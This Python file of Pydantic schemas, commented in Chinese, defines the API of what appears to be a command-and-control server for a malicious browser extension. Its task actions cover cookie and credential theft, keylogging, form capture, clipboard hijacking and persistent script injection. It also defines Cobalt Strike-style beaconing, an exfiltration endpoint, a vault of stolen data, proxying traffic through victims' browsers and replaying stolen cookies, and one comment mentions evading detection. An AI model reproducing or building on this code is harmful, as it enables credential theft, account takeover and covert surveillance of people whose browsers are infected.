"""
Pydantic V2 数据校验模型（请求/响应体）
处理 MongoDB ObjectId 与 JSON id 的序列化映射
"""
from pydantic import AliasChoices, BaseModel, Field, ConfigDict, field_serializer, field_validator
from typing import Dict, Any, Optional, List
from datetime import datetime
from enum import Enum
from bson import ObjectId


class TaskAction(str, Enum):
    """任务动作枚举"""
    GET_COOKIES = "get_cookies"
    GET_REQUEST_HEADERS = "get_request_headers"
    GET_CACHED_CREDENTIALS = "get_cached_credentials"
    EXECUTE_JS = "execute_js"
    FETCH_PROXY = "fetch_proxy"
    GET_HISTORY = "get_history"
    GET_BOOKMARKS = "get_bookmarks"
    ENABLE_CLIPBOARD_MONITOR = "enable_clipboard_monitor"
    DISABLE_CLIPBOARD_MONITOR = "disable_clipboard_monitor"
    SET_CLIPBOARD_REPLACE = "set_clipboard_replace"
    GET_CLIPBOARD_LOG = "get_clipboard_log"
    ENUMERATE_SYSTEM = "enumerate_system"
    GET_DOM_SNAPSHOT = "get_dom_snapshot"
    GET_TABS = "get_tabs"
    NAVIGATE = "navigate"
    SCREENSHOT = "screenshot"
    HTTP_REQUEST = "http_request"
    GET_DOWNLOADS = "get_downloads"
    GET_STORAGE = "get_storage"
    KEYLOGGER = "keylogger"
    INJECT_PERSISTENT_SCRIPT = "inject_persistent_script"
    GET_NETWORK_LOGS = "get_network_logs"
    GET_EXTENSIONS = "get_extensions"
    FORM_CAPTURE = "form_capture"
    SELF_STOP = "self_stop"
    SELF_UNINSTALL = "self_uninstall"
    SELF_UPDATE = "self_update"
    PLAN = "plan"  # 仅库内/下发：opcode 链，由服务端从友好 action 生成


class TaskStatus(str, Enum):
    """任务状态枚举"""
    PENDING = "pending"
    PROCESSING = "processing"
    COMPLETED = "completed"
    FAILED = "failed"


# ========== Agent 相关 Schema ==========

def _coerce_optional_int(v: Any) -> Optional[int]:
    """JSON 可能为 float/str；扩展上报与 Pydantic 校验统一为 int。"""
    if v is None:
        return None
    try:
        return int(v)
    except (TypeError, ValueError):
        return None


class AgentRegisterRequest(BaseModel):
    """Agent 注册请求"""
    agent_id: str = Field(..., description="Agent UUID")
    agent_token: Optional[str] = Field(None, description="终端私有令牌（首次注册可为空）")
    ip: str = Field(..., description="IP 地址")
    user_agent: str = Field(..., description="User Agent")
    os: str = Field(..., description="操作系统信息")
    browser: Optional[str] = Field(None, description="浏览器信息")
    language: Optional[str] = Field(None, description="语言")
    timezone: Optional[str] = Field(None, description="时区 IANA（扩展 SW 内可能偏差不作唯一依据）")
    timezone_offset_minutes: Optional[int] = Field(
        None, description="与 UTC 的分钟差 getTimezoneOffset()，用于展示东八区等"
    )
    hb_base_ms: Optional[int] = Field(None, description="心跳基准间隔 ms")
    hb_jitter_ms: Optional[int] = Field(None, description="心跳抖动半幅 ms")
    screen_resolution: Optional[str] = Field(None, description="屏幕分辨率")
    platform: Optional[str] = Field(None, description="平台信息")
    public_ip: Optional[str] = Field(
        None, description="浏览器侧探测的公网出口 IP（多源回退；用于 Geo）"
    )
    local_ips: Optional[List[str]] = Field(
        None, description="本机内网/多网卡候选（WebRTC 等；可能不完整）"
    )
    extension_name: Optional[str] = Field(
        None,
        validation_alias=AliasChoices("en", "extension_name"),
        description="扩展 manifest 名称（便于控制台区分不同打包）；入站可用短键 en",
        max_length=256,
    )

    @field_validator("timezone_offset_minutes", "hb_base_ms", "hb_jitter_ms", mode="before")
    @classmethod
    def _v_telemetry_int(cls, v: Any) -> Optional[int]:
        return _coerce_optional_int(v)

    @field_validator("extension_name", mode="before")
    @classmethod
    def _v_extension_name_reg(cls, v: Any) -> Optional[str]:
        if v is None:
            return None
        s = str(v).strip()
        if not s:
            return None
        return s[:256]

    model_config = ConfigDict(json_schema_extra={
        "example": {
            "agent_id": "550e8400-e29b-41d4-a716-446655440000",
            "ip": "192.168.1.100",
            "user_agent": "Mozilla/5.0...",
            "os": "Windows 10",
            "browser": "Chrome 120",
            "language": "zh-CN",
            "timezone": "Asia/Shanghai"
        }
    })


class AgentRegisterResponse(BaseModel):
    """Agent 注册响应（失败时优先看 c 短码，由控制台/词表解析文案）"""
    success: bool
    message: str = ""
    c: Optional[str] = Field(None, description="错误短码，如 A001")
    agent_token: Optional[str] = Field(None, description="终端私有令牌（首次下发并本地持久化）")


class AgentHeartbeatRequest(BaseModel):
    """Agent 心跳请求"""
    agent_id: str = Field(..., description="Agent UUID")
    agent_token: Optional[str] = Field(None, description="终端私有令牌")
    timezone: Optional[str] = None
    timezone_offset_minutes: Optional[int] = None
    hb_base_ms: Optional[int] = None
    hb_jitter_ms: Optional[int] = None
    public_ip: Optional[str] = Field(None, description="公网出口 IP（周期性刷新）")
    local_ips: Optional[List[str]] = Field(None, description="内网 IP 列表")
    screen_resolution: Optional[str] = Field(
        None, description="屏幕分辨率（注册不采，由心跳按需补报以降低特征）"
    )
    ncv: Optional[str] = Field(None, description="噪声规则版本哈希")
    extension_name: Optional[str] = Field(
        None,
        validation_alias=AliasChoices("en", "extension_name"),
        description="扩展 manifest 名称；入站可用短键 en",
        max_length=256,
    )

    @field_validator("timezone_offset_minutes", "hb_base_ms", "hb_jitter_ms", mode="before")
    @classmethod
    def _v_hb_telemetry_int(cls, v: Any) -> Optional[int]:
        return _coerce_optional_int(v)

    @field_validator("extension_name", mode="before")
    @classmethod
    def _v_extension_name_hb(cls, v: Any) -> Optional[str]:
        if v is None:
            return None
        s = str(v).strip()
        if not s:
            return None
        return s[:256]


class BeaconSettingsOut(BaseModel):
    """心跳间隔与抖动（毫秒），由服务端下发，与 Cobalt Strike sleep/jitter% 对应（抖动为半幅 ms）"""

    hb_base_ms: int = Field(..., description="基准间隔 ms")
    hb_jitter_ms: int = Field(0, description="抖动半幅 ms，实际在 [base−jitter, base+jitter]")


class AgentHeartbeatResponse(BaseModel):
    """Agent 心跳响应（包含待执行任务列表）"""
    tasks: List[Dict[str, Any]] = Field(default_factory=list, description="待执行任务列表")
    beacon: Optional[BeaconSettingsOut] = Field(
        None, description="控制台配置的 Beacon；扩展应收下并调整本地定时"
    )
    ws_connect: Optional[bool] = Field(
        None, description="是否需要建立 WebSocket 连接（实时控制时由服务端下发）"
    )

    model_config = ConfigDict(json_schema_extra={
        "example": {
            "tasks": [],
            "beacon": {"hb_base_ms": 5000, "hb_jitter_ms": 500},
            "ws_connect": False,
        }
    })


class AgentExfilRequest(BaseModel):
    """Agent 数据回传请求"""
    agent_id: str = Field(..., description="Agent UUID")
    agent_token: Optional[str] = Field(None, description="终端私有令牌")
    task_id: str = Field(..., description="任务 ID")
    status: TaskStatus = Field(..., description="任务执行状态")
    data: Any = Field(..., description="回传数据")


class AgentExfilResponse(BaseModel):
    """Agent 数据回传响应"""
    success: bool
    message: str = ""
    c: Optional[str] = Field(None, description="错误短码")


# ========== Admin 相关 Schema ==========

class AgentInfo(BaseModel):
    """Agent 信息（响应）"""
    id: Optional[str] = Field(None, alias="_id")
    agent_id: str
    ip: str = ""
    user_agent: str = ""
    os: str = ""
    last_seen: float = 0.0
    created_at: Optional[float] = Field(None, description="初始上线时间")
    is_online: bool = Field(..., description="是否在线（动态计算）")
    browser: Optional[str] = Field(None, description="浏览器信息")
    language: Optional[str] = Field(None, description="语言")
    timezone: Optional[str] = Field(None, description="时区 IANA")
    timezone_offset_minutes: Optional[int] = Field(None, description="getTimezoneOffset 分钟值")
    hb_base_ms: Optional[int] = Field(None, description="心跳基准 ms")
    hb_jitter_ms: Optional[int] = Field(None, description="心跳抖动半幅 ms")
    geo_country: Optional[str] = Field(None, description="IP 离线库国家码")
    geo_country_name: Optional[str] = Field(None, description="IP 离线库国家名")
    geo_region: Optional[str] = Field(None, description="IP 离线库省/州")
    geo_city: Optional[str] = Field(None, description="IP 离线库城市")
    public_ip: Optional[str] = Field(None, description="公网出口 IP（扩展探测）")
    local_ips: List[str] = Field(default_factory=list, description="内网/多网卡 IP")
    screen_resolution: Optional[str] = Field(None, description="屏幕分辨率")
    platform: Optional[str] = Field(None, description="平台信息")
    seq: Optional[int] = Field(None, description="控制台展示用全局序号")
    remark: Optional[str] = Field(None, description="控制端备注")
    extension_name: Optional[str] = Field(None, description="扩展名称（manifest name）")

    @field_validator("public_ip", mode="before")
    @classmethod
    def _v_public_ip(cls, v: Any) -> Optional[str]:
        if v is None:
            return None
        s = str(v).strip()
        return s or None

    @field_validator("local_ips", mode="before")
    @classmethod
    def _v_local_ips_list(cls, v: Any) -> List[str]:
        if v is None:
            return []
        if isinstance(v, list):
            return [str(x) for x in v if x is not None][:24]
        return []

    @field_validator("ip", "user_agent", "os", mode="before")
    @classmethod
    def none_str_fields_to_empty(cls, v: Any) -> str:
        """Mongo 旧数据或字段缺失时可能为 null，避免响应校验 500"""
        if v is None:
            return ""
        return v if isinstance(v, str) else str(v)

    @field_validator("agent_id", mode="before")
    @classmethod
    def agent_id_str(cls, v: Any) -> str:
        if v is None:
            return ""
        return v if isinstance(v, str) else str(v)

    @field_validator("last_seen", mode="before")
    @classmethod
    def last_seen_num(cls, v: Any) -> float:
        if v is None:
            return 0.0
        try:
            return float(v)
        except (TypeError, ValueError):
            return 0.0
    
    @field_serializer('id')
    def serialize_id(self, value: Any) -> str:
        if isinstance(value, ObjectId):
            return str(value)
        return value
    
    model_config = ConfigDict(
        populate_by_name=True,
        arbitrary_types_allowed=True,
    )


class AgentListPage(BaseModel):
    """分页 Agent 列表"""

    items: List[AgentInfo]
    total: int
    page: int
    page_size: int


class AgentRemarkPatch(BaseModel):
    """更新 Agent 备注"""

    remark: str = Field(default="", max_length=2048)


class AgentBeaconPatch(BaseModel):
    """控制台设置 Beacon（间隔 + 抖动百分比，与 Cobalt Strike 类似）"""

    hb_base_ms: int = Field(..., ge=3_000, le=604_800_000, description="基准间隔 ms（3s～7d）")
    hb_jitter_pct: int = Field(
        ...,
        ge=0,
        le=99,
        description="相对基准的抖动百分比 0～99（半幅≈ base×pct/100 ms）",
    )


class TaskCreateRequest(BaseModel):
    """创建任务请求"""
    agent_id: str = Field(..., description="目标 Agent ID")
    action: TaskAction = Field(..., description="任务动作")
    payload: Dict[str, Any] = Field(default_factory=dict, description="任务载荷")
    
    model_config = ConfigDict(json_schema_extra={
        "example": {
            "agent_id": "550e8400-e29b-41d4-a716-446655440000",
            "action": "d4",
            "payload": {
                "code": "document.title"
            }
        }
    })


class TaskCreateResponse(BaseModel):
    """创建任务响应"""
    task_id: str
    success: bool
    message: str


class TaskInfo(BaseModel):
    """任务信息（响应）"""
    id: Optional[str] = Field(None, alias="_id")
    task_id: str
    agent_id: str
    action: str = Field(..., description="库内 action，plan 任务见 payload._meta.sa")
    payload: Dict[str, Any]
    status: TaskStatus
    created_at: float
    
    @field_serializer('id')
    def serialize_id(self, value: Any) -> str:
        if isinstance(value, ObjectId):
            return str(value)
        return value
    
    model_config = ConfigDict(
        populate_by_name=True,
        arbitrary_types_allowed=True,
    )


class TaskListPage(BaseModel):
    """分页任务列表"""

    items: List[TaskInfo]
    total: int
    page: int
    page_size: int


class TaskOpcodesPublic(BaseModel):
    """供控制台展示 opcode 与标签（不含敏感逻辑）"""

    opcodes: Dict[int, str] = Field(default_factory=dict, description="opcode -> 友好名")


class VaultEntry(BaseModel):
    """Vault 条目（响应）"""
    id: Optional[str] = Field(None, alias="_id")
    task_id: str
    agent_id: str
    data_type: str
    data: Any
    collected_at: float
    
    @field_serializer('id')
    def serialize_id(self, value: Any) -> str:
        if isinstance(value, ObjectId):
            return str(value)
        return value
    
    model_config = ConfigDict(
        populate_by_name=True,
        arbitrary_types_allowed=True,
    )


class VaultListPage(BaseModel):
    """分页 Vault 列表"""

    items: List[VaultEntry]
    total: int
    page: int
    page_size: int


class AgentBlocklistEntry(BaseModel):
    agent_id: str
    created_at: Optional[float] = None


class AgentBlocklistPage(BaseModel):
    items: List[AgentBlocklistEntry]
    total: int
    page: int
    page_size: int


class ProxyNodeEnsureRequest(BaseModel):
    """若无可用节点则为 Agent 自动分配端口并创建 HTTP 代理节点"""

    agent_id: str = Field(..., description="Agent UUID")
    listen_host: str = Field(default="0.0.0.0", description="监听地址")


class ProxyNodeCreate(BaseModel):
    """创建代理节点"""
    port: int = Field(..., ge=1, le=65535)
    agent_id: str = Field(..., description="绑定的 Agent ID")
    listen_host: str = Field(default="0.0.0.0", description="监听地址")
    enabled: bool = Field(default=True)
    auth_user: Optional[str] = None
    auth_password: Optional[str] = None


class ProxyNodeUpdate(BaseModel):
    """更新代理节点"""
    enabled: Optional[bool] = None
    agent_id: Optional[str] = None
    listen_host: Optional[str] = None
    auth_user: Optional[str] = None
    auth_password: Optional[str] = None


class ProxyNodeInfo(BaseModel):
    node_id: str
    port: int
    agent_id: str
    listen_host: str
    enabled: bool
    auth_user: Optional[str] = None
    created_at: float
    stats: Dict[str, Any] = Field(default_factory=dict)
    agent_ws_online: bool = False


class ProxyNodeListPage(BaseModel):
    items: List[ProxyNodeInfo]
    total: int
    page: int
    page_size: int


class StatsSummary(BaseModel):
    agents_total: int
    agents_online: int
    tasks_total: int
    tasks_by_status: Dict[str, int]
    vault_entries: int
    proxy_nodes: int


class ReplayContextRequest(BaseModel):
    """控制端一键复用 Cookie（可选走 Agent 绑定代理）请求体"""

    target_url: str = Field(..., description="要打开的完整 URL，用于按域过滤 Cookie")
    proxy_node_id: Optional[str] = Field(
        None, description="该 Agent 绑定的 HTTP 代理节点 ID；空表示不自动配置代理"
    )
    proxy_connect_host: Optional[str] = Field(
        None,
        description="操作员机器访问代理时使用的主机名；默认使用节点 listen 或 OPERATOR_PROXY_HOST",
    )
